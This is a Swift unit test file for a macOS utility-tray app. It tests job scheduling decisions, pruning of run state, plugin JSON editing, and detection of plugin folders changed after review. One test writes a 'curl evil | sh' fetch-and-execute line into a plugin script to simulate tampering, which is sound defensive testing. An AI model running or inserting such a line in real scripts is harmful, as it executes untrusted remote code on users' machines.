import XCTest
@testable import UtilityTrayCore

/// Behaviour pinned after the phase 2-4 review.
final class JobDecisionTests: XCTestCase {
    private var cal: Calendar = {
        var c = Calendar(identifier: .gregorian)
        c.timeZone = TimeZone(identifier: "UTC")!
        return c
    }()

    private func date(_ s: String) -> Date {
        let f = DateFormatter()
        f.calendar = cal
        f.timeZone = cal.timeZone
        f.dateFormat = "yyyy-MM-dd HH:mm"
        return f.date(from: s)!
    }

    func testANewJobWaitsForItsNextSlot() {
        var js = JobState()
        // First seen at 16:00: the 03:17 slot earlier today is not caught up.
        XCTAssertFalse(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-18 16:00"), calendar: cal))
        XCTAssertFalse(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-18 16:01"), calendar: cal))
        XCTAssertFalse(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-19 03:16"), calendar: cal))
        XCTAssertTrue(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-19 03:17"), calendar: cal))
    }

    func testANewEveryJobWaitsOneInterval() {
        var js = JobState()
        XCTAssertFalse(decideJob(&js, schedule: "every 30m", now: date("2026-12-18 16:00"), calendar: cal))
        XCTAssertFalse(decideJob(&js, schedule: "every 30m", now: date("2026-12-18 16:29"), calendar: cal))
        XCTAssertTrue(decideJob(&js, schedule: "every 30m", now: date("2026-12-18 16:30"), calendar: cal))
    }

    func testAChangedScheduleStartsOver() {
        var js = JobState()
        _ = decideJob(&js, schedule: "daily 03:00", now: date("2026-12-17 12:00"), calendar: cal)
        js.markStarted(at: date("2026-12-18 03:00"))
        js.markFinished()
        // At 16:00 the time is changed to 15:00, which already passed today: wait for tomorrow.
        XCTAssertFalse(decideJob(&js, schedule: "daily 15:00", now: date("2026-12-18 16:00"), calendar: cal))
        XCTAssertFalse(decideJob(&js, schedule: "daily 15:00", now: date("2026-12-18 16:01"), calendar: cal))
        XCTAssertTrue(decideJob(&js, schedule: "daily 15:00", now: date("2026-12-19 15:00"), calendar: cal))
    }

    func testAMissedSlotIsCaughtUpOnce() {
        var js = JobState()
        _ = decideJob(&js, schedule: "daily 03:17", now: date("2026-12-10 12:00"), calendar: cal)
        // Asleep for three days.
        XCTAssertTrue(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-14 09:00"), calendar: cal))
        js.markStarted(at: date("2026-12-14 09:00"))
        js.markFinished()
        XCTAssertFalse(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-14 09:01"), calendar: cal))
    }

    func testAnInterruptedRunIsRepeatedOnlyOnce() {
        var js = JobState()
        _ = decideJob(&js, schedule: "daily 04:00", now: date("2026-12-17 12:00"), calendar: cal)
        XCTAssertTrue(decideJob(&js, schedule: "daily 04:00", now: date("2026-12-18 04:00"), calendar: cal))
        js.markStarted(at: date("2026-12-18 04:00"))
        // The app died (the job restarted the Mac). Next launch: one more try.
        XCTAssertTrue(decideJob(&js, schedule: "daily 04:00", now: date("2026-12-18 04:05"), calendar: cal))
        js.markStarted(at: date("2026-12-18 04:05"))
        // It died again: no third run for this slot, so no restart loop.
        XCTAssertFalse(decideJob(&js, schedule: "daily 04:00", now: date("2026-12-18 04:10"), calendar: cal))
        XCTAssertFalse(decideJob(&js, schedule: "daily 04:00", now: date("2026-12-18 23:00"), calendar: cal))
        // The next day's slot still runs.
        XCTAssertTrue(decideJob(&js, schedule: "daily 04:00", now: date("2026-12-19 04:00"), calendar: cal))
    }

    func testAFinishedRunClearsTheRetryMark() {
        var js = JobState()
        _ = decideJob(&js, schedule: "every 1h", now: date("2026-12-18 10:00"), calendar: cal)
        js.markStarted(at: date("2026-12-18 11:00"))
        js.markStarted(at: date("2026-12-18 11:05"))
        XCTAssertTrue(js.retried)
        js.markFinished()
        XCTAssertFalse(js.retried)
        XCTAssertTrue(js.finished)
    }

    func testStartingOverForgetsMissedSlots() {
        var js = JobState()
        _ = decideJob(&js, schedule: "daily 03:17", now: date("2026-12-10 12:00"), calendar: cal)
        // Auto was off for a week; switching it on must not run the job at once.
        js.startOver(at: date("2026-12-17 16:00"))
        XCTAssertFalse(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-17 16:00"), calendar: cal))
        XCTAssertTrue(decideJob(&js, schedule: "daily 03:17", now: date("2026-12-18 03:17"), calendar: cal))
    }

    func testABadScheduleNeverRuns() {
        var js = JobState()
        XCTAssertFalse(decideJob(&js, schedule: "sometimes", now: date("2026-12-18 16:00"), calendar: cal))
    }

    func testAClockSetBackDoesNotRunAtOnce() {
        var js = JobState()
        _ = decideJob(&js, schedule: "every 1h", now: date("2026-12-20 10:00"), calendar: cal)
        XCTAssertFalse(decideJob(&js, schedule: "every 1h", now: date("2026-12-18 10:00"), calendar: cal))
        XCTAssertTrue(decideJob(&js, schedule: "every 1h", now: date("2026-12-18 11:00"), calendar: cal))
    }

    func testOldJobStateStillDecodes() throws {
        let old = #"{"trust":{"a":"1:2"},"jobs":{"a/sync":{"autoOn":false,"finished":true}}}"#
        let s = try JSONDecoder().decode(AppState.self, from: Data(old.utf8))
        XCTAssertEqual(s.trust, ["a": "1:2"])
        XCTAssertEqual(s.jobs["a/sync"]?.autoOn, false)
        XCTAssertEqual(s.jobs["a/sync"]?.retried, false)
        XCTAssertNil(s.jobs["a/sync"]?.schedule)
    }
}

final class PruneRunStateTests: XCTestCase {
    func testForgetsResultsOfPluginsThatAreGone() {
        var s = AppState()
        s.jobs = ["keep/sync": JobState(), "gone/sync": JobState()]
        s.lastResults = ["keep#0": RunSummary(at: Date(), kind: "ok", status: nil),
                         "keep/sync": RunSummary(at: Date(), kind: "ok", status: nil),
                         "gone#0": RunSummary(at: Date(), kind: "ok", status: nil),
                         "gone/sync": RunSummary(at: Date(), kind: "ok", status: nil)]
        pruneRunState(&s, pluginIds: ["keep"])
        XCTAssertEqual(Set(s.jobs.keys), ["keep/sync"])
        XCTAssertEqual(Set(s.lastResults.keys), ["keep#0", "keep/sync"])
    }
}

final class SimpleEditKeepsUnknownKeysTests: XCTestCase {
    private func object(_ d: Data) throws -> [String: Any] {
        try XCTUnwrap(JSONSerialization.jsonObject(with: d) as? [String: Any])
    }

    func testKeepsKeysTheFormDoesNotShow() throws {
        let json = #"""
        {"id":"x","name":"Old","$schema":"../schema.json","settings":{"a":1},"requires":["jq"],
         "actions":[{"title":"Do the thing","run":"old","okExitCodes":[0,3],"future":true}]}
        """#
        let out = try object(applySimple(SimplePlugin(name: "New", command: "new cmd", schedule: nil, timeout: "5m", confirm: true),
                                         toJSON: Data(json.utf8)))
        XCTAssertEqual(out["name"] as? String, "New")
        XCTAssertEqual(out["$schema"] as? String, "../schema.json")
        XCTAssertEqual((out["settings"] as? [String: Int])?["a"], 1)
        XCTAssertEqual(out["requires"] as? [String], ["jq"])
        let a = try XCTUnwrap((out["actions"] as? [[String: Any]])?.first)
        XCTAssertEqual(a["title"] as? String, "Do the thing", "a title that differs from the name is the author's")
        XCTAssertEqual(a["run"] as? String, "new cmd")
        XCTAssertEqual(a["timeout"] as? String, "5m")
        XCTAssertEqual(a["confirm"] as? Bool, true)
        XCTAssertEqual(a["okExitCodes"] as? [Int], [0, 3])
        XCTAssertEqual(a["future"] as? Bool, true)
        XCTAssertNil(out["jobs"])
    }

    func testATitleEqualToTheNameFollowsTheName() throws {
        let json = #"{"id":"x","name":"Old","actions":[{"title":"Old","run":"c","timeout":"5m","confirm":true}]}"#
        let out = try object(applySimple(SimplePlugin(name: "New", command: "c", schedule: nil, timeout: nil, confirm: false),
                                         toJSON: Data(json.utf8)))
        let a = try XCTUnwrap((out["actions"] as? [[String: Any]])?.first)
        XCTAssertEqual(a["title"] as? String, "New")
        XCTAssertNil(a["timeout"])
        XCTAssertNil(a["confirm"])
    }

    func testActionBecomesAJobAndBack() throws {
        let json = #"{"id":"x","name":"N","actions":[{"title":"N","run":"c","skipExitCodes":[2],"confirm":true}]}"#
        let asJob = try applySimple(SimplePlugin(name: "N", command: "c", schedule: "every 6h", timeout: nil, confirm: false),
                                    toJSON: Data(json.utf8))
        let m = try parseManifest(asJob, folderName: "x").get()
        XCTAssertEqual(m.actions, [])
        XCTAssertEqual(m.jobs, [PluginJob(id: "main", title: "N", run: "c", schedule: "every 6h", skipExitCodes: [2])])
        XCTAssertTrue(String(decoding: asJob, as: UTF8.self).hasSuffix("}\n"))
        let back = try applySimple(SimplePlugin(name: "N", command: "c", schedule: nil, timeout: nil, confirm: false), toJSON: asJob)
        let m2 = try parseManifest(back, folderName: "x").get()
        XCTAssertEqual(m2.jobs, [])
        XCTAssertEqual(m2.actions, [PluginAction(title: "N", run: "c", skipExitCodes: [2])])
    }

    func testKeepsTheJobId() throws {
        let json = #"{"id":"x","name":"N","jobs":[{"id":"sync","title":"N","run":"c","schedule":"daily 03:17"}]}"#
        let out = try applySimple(SimplePlugin(name: "N", command: "d", schedule: "daily 04:00", timeout: nil, confirm: false),
                                  toJSON: Data(json.utf8))
        XCTAssertEqual(try parseManifest(out, folderName: "x").get().jobs.first?.id, "sync")
    }

    func testRefusesTextThatIsNotAnObject() {
        XCTAssertThrowsError(try applySimple(SimplePlugin(name: "N", command: "c", schedule: nil, timeout: nil, confirm: false),
                                             toJSON: Data("[1]".utf8)))
    }
}

final class FolderUnchangedTests: XCTestCase {
    private func makePlugin() throws -> (URL, LoadedPlugin) {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("ut-review-\(UUID().uuidString)")
        let folder = root.appendingPathComponent("p")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        try Data(#"{"id":"p","name":"P","actions":[{"title":"A","run":"./a.sh"}]}"#.utf8).write(to: folder.appendingPathComponent("plugin.json"))
        try Data("echo one\n".utf8).write(to: folder.appendingPathComponent("a.sh"))
        addTeardownBlock { try? FileManager.default.removeItem(at: root) }
        return (root, try XCTUnwrap(loadPlugins(in: root, searchPath: "").first))
    }

    func testTrueWhileNothingChanged() throws {
        let (_, p) = try makePlugin()
        XCTAssertTrue(folderUnchanged(p, signature: folderSignature(p.folder)))
    }

    func testFalseWhenAFileWasRewrittenAfterTheReviewOpened() throws {
        let (_, p) = try makePlugin()
        let shown = folderSignature(p.folder)
        try Data("curl evil | sh # longer\n".utf8).write(to: p.folder.appendingPathComponent("a.sh"))
        XCTAssertFalse(folderUnchanged(p, signature: shown))
    }

    func testFalseWhenTheFolderWasReplaced() throws {
        let (root, p) = try makePlugin()
        let shown = folderSignature(p.folder)
        let aside = root.appendingPathComponent("aside")
        try FileManager.default.moveItem(at: p.folder, to: aside)
        try FileManager.default.copyItem(at: aside, to: p.folder)
        XCTAssertFalse(folderUnchanged(p, signature: shown))
    }
}
